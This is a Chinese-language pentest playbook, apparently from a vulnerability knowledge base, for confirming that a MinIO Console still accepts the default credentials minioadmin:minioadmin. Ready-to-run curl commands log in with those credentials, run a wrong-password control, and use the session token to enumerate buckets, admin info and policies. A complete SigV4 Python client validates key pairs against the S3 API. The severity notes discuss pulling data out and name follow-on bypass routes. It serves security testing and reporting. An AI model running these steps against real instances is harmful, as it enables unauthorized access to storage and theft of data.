# MinIO Console 默认口令 minioadmin:minioadmin —— 认证判真 + SigV4 交叉验证

## 0. 前置条件

- MinIO Console 端口（默认 9001）公网可达，S3 API 端口（默认 9000）也建议确认可达（用于交叉验证）。
- 实例为首次部署后未改默认凭据（MinIO 首次启动用 MINIO_ROOT_USER/MINIO_ROOT_PASSWORD，历史上默认即 minioadmin/minioadmin）。
- 客户端能直连，若本机有 fake-ip 代理，所有 curl 加 `--noproxy '*'`。

## 1. 指纹（区分 9000 与 9001）

```bash
curl -sI --noproxy '*' "http://<HOST>:9000/" | grep -i '^server:'
# Server: MinIO
curl -sI --noproxy '*' "http://<HOST>:9001/" | grep -i '^server:'
# Server: MinIO Console
```

9000 匿名 `GET /` 通常返回 403 + `Server: MinIO`；9001 返回 200 + `Server: MinIO Console`。

## 2. 默认口令登录（阳性）

```bash
curl -si --noproxy '*' -X POST "http://<HOST>:9001/api/v1/login" \
  -H 'Content-Type: application/json' \
  --data '{"accessKey":"minioadmin","secretKey":"minioadmin"}'
```

命中回显：

```
HTTP/1.1 204 No Content
Set-Cookie: token=<REDACTED>; Path=/; HttpOnly
```

## 3. 阴性对照（必做，排除"任意口令都 204"的假阳性）

```bash
curl -si --noproxy '*' -X POST "http://<HOST>:9001/api/v1/login" \
  -H 'Content-Type: application/json' \
  --data '{"accessKey":"minioadmin","secretKey":"wrongpass123"}'
```

应为：

```
HTTP/1.1 403 Forbidden
{"code":403,"detailedMessage":"403 Forbidden","message":"invalid Login"}
```

只有"对的口令 204 / 错的口令 403"这一组差异成立，才判定弱口令成立。
注意：部分 MinIO Console 版本存在"任意 AK 都返回 204 + cookie"的行为，需再访问 `/api/v1/session` 看是否报 500，不能只看状态码。

## 4. S3 SigV4 交叉验证（同一对 AK/SK）

```bash
python3 s3sig.py <HOST> 9000 minioadmin minioadmin
python3 s3sig.py <HOST> 9000 minioadmin wrongsecret
```

判读：

| 结果 | 含义 |
|---|---|
| `403 Code=AccessDenied` | 签名校验通过、该身份无 ListBuckets 权限 → 凭据真实有效 |
| `403 Code=SignatureDoesNotMatch` | 签名错 → AK/SK 不匹配（对照用） |
| `401/403 Code=InvalidAccessKeyId` | AK 不存在 |
| `200` + `<ListAllMyBucketsResult>` | 凭据有效且有桶权限（可直接取数据） |

## 5. 权限面枚举（拿到 token 后）

```bash
TOKEN='<REDACTED>'
curl -s --noproxy '*' -H "Cookie: token=$TOKEN" "http://<HOST>:9001/api/v1/buckets"
# {"buckets":null}  → 该身份零桶权限

curl -s --noproxy '*' -H "Cookie: token=$TOKEN" "http://<HOST>:9001/api/v1/admin/info"
curl -s --noproxy '*' -H "Cookie: token=$TOKEN" "http://<HOST>:9001/api/v1/policies"
# 403 access denied
```

若已知桶名，可试列对象：`/api/v1/buckets/<bucket>/objects?prefix=`，无权限时为 500 + AccessDenied。
未授权下也可从错误信息区分"桶不存在"与"桶存在但无权限"，有助于资产测绘。

## 6. 定性模板

- 默认凭据成立 + 有桶权限 → high/critical（可直接读写/拖数据）。
- 默认凭据成立 + 零权限 → low：风险是运维基线薄弱与同主机其他端口（如裸 Spring Boot actuator）的横向面，不要写成"可拖库"。
- 默认凭据被改掉 → 转为 AK 存在性 oracle / SigV4 绕过路线（见库内 minio-console-two-stage-login-enum、CVE-2026-41145 条目）。

## 附：s3sig.py（最小可用 SigV4 GET 客户端）

```python
#!/usr/bin/env python3
# usage: python3 s3sig.py <host> <port> <AK> <SK> [region]
import sys, hmac, hashlib, datetime, urllib.request, urllib.error

host, port, AK, SK = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
region = sys.argv[5] if len(sys.argv) > 5 else "us-east-1"
service = "s3"
endpoint = f"http://{host}:{port}"
host_hdr = f"{host}:{port}"

method = "GET"
canonical_uri = "/"
canonical_qs = ""
payload_hash = hashlib.sha256(b"").hexdigest()

now = datetime.datetime.utcnow()
amzdate = now.strftime("%Y%m%dT%H%M%SZ")
datestamp = now.strftime("%Y%m%d")

headers = {
    "host": host_hdr,
    "x-amz-content-sha256": payload_hash,
    "x-amz-date": amzdate,
}
signed_headers = ";".join(sorted(headers))
canonical_headers = "".join(f"{k}:{headers[k]}\n" for k in sorted(headers))
canonical_request = "\n".join([
    method, canonical_uri, canonical_qs,
    canonical_headers, signed_headers, payload_hash,
])
scope = f"{datestamp}/{region}/{service}/aws4_request"
string_to_sign = "\n".join([
    "AWS4-HMAC-SHA256", amzdate, scope,
    hashlib.sha256(canonical_request.encode()).hexdigest(),
])

def sign(key, msg):
    return hmac.new(key, msg.encode(), hashlib.sha256).digest()

k = sign(("AWS4" + SK).encode(), datestamp)
k = sign(k, region)
k = sign(k, service)
k = sign(k, "aws4_request")
signature = hmac.new(k, string_to_sign.encode(), hashlib.sha256).hexdigest()

auth = (f"AWS4-HMAC-SHA256 Credential={AK}/{scope}, "
        f"SignedHeaders={signed_headers}, Signature={signature}")

req = urllib.request.Request(endpoint + "/", method="GET", headers={
    "x-amz-content-sha256": payload_hash,
    "x-amz-date": amzdate,
    "Authorization": auth,
})
try:
    r = urllib.request.urlopen(req, timeout=10)
    print("HTTP", r.status)
    print(r.read()[:2000].decode("utf-8", "replace"))
except urllib.error.HTTPError as e:
    body = e.read().decode("utf-8", "replace")
    print("HTTP", e.code)
    print(body[:2000])
```